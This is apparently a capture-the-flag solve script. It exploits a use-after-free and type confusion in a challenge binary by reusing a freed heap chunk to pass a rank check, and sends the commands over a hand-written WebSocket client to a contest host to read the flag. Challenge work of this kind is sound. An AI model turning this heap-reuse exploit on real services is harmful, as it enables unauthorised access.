#!/usr/bin/env python3
# c27: UAF/type-confusion。record は malloc(0x10) で unit ポインタを保持する。
# DISBAND で unit(0x38 chunk) を free した後、同じサイズの NOTE を malloc すると
# その chunk を再利用できる。NOTE のオフセット 0x10 に 'S' を置くと、
# 宙ぶらりんの record 経由で cmd_advanced の rank=='S' 判定を通り、flag.txt を読む。
#
# 手順: FORM I x / OP 1:NESW（record 1 を作る）/ DISBAND 1 / NOTE A*16+'S' / ADVANCED 1
#
# ローカル: python -I solve.py            → sandbox 内の stdio（別途）
# リモート: REMOTE=1 python -I solve.py   → ws://pwn-04.ctfd.contest/websockify (websockify, binary)
import os, sys, re, socket, base64, struct, time

CMDS = [b"FORM I alpha", b"OP 1:NESW", b"DISBAND 1",
        b"NOTE AAAAAAAAAAAAAAAAS", b"ADVANCED 1"]

def ws_connect(host, port, path):
    s = socket.create_connection((host, port), timeout=15)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
           f"Sec-WebSocket-Version: 13\r\nSec-WebSocket-Protocol: binary\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        buf += s.recv(4096)
    assert b"101" in buf.split(b"\r\n", 1)[0], buf[:200]
    return s

def ws_send(s, data):  # masked binary frame
    mask = os.urandom(4)
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    n = len(data)
    hdr = b"\x82"
    if n < 126: hdr += struct.pack("B", 0x80 | n)
    elif n < 65536: hdr += struct.pack("!BH", 0x80 | 126, n)
    else: hdr += struct.pack("!BQ", 0x80 | 127, n)
    s.sendall(hdr + mask + masked)

def ws_recv_payloads(s, timeout=8):
    s.settimeout(timeout)
    data, out = b"", b""
    end = time.time() + timeout
    while time.time() < end:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk: break
        data += chunk
        while len(data) >= 2:
            b0, b1 = data[0], data[1]
            ln = b1 & 0x7f; off = 2
            if ln == 126: ln = struct.unpack("!H", data[2:4])[0]; off = 4
            elif ln == 127: ln = struct.unpack("!Q", data[2:10])[0]; off = 10
            if len(data) < off + ln: break
            out += data[off:off+ln]; data = data[off+ln:]
        if b"certificate" in out or b"FLAG" in out: break
    return out

host = "pwn-04.ctfd.contest"
s = ws_connect(host, 80, "/websockify")
time.sleep(0.3)
for c in CMDS:
    ws_send(s, c + b"\n")
    time.sleep(0.4)
data = ws_recv_payloads(s)
sys.stdout.buffer.write(data); print()
m = re.search(rb"FLAG\{[^}]*\}", data)
if m: print("FLAG:", m.group().decode())
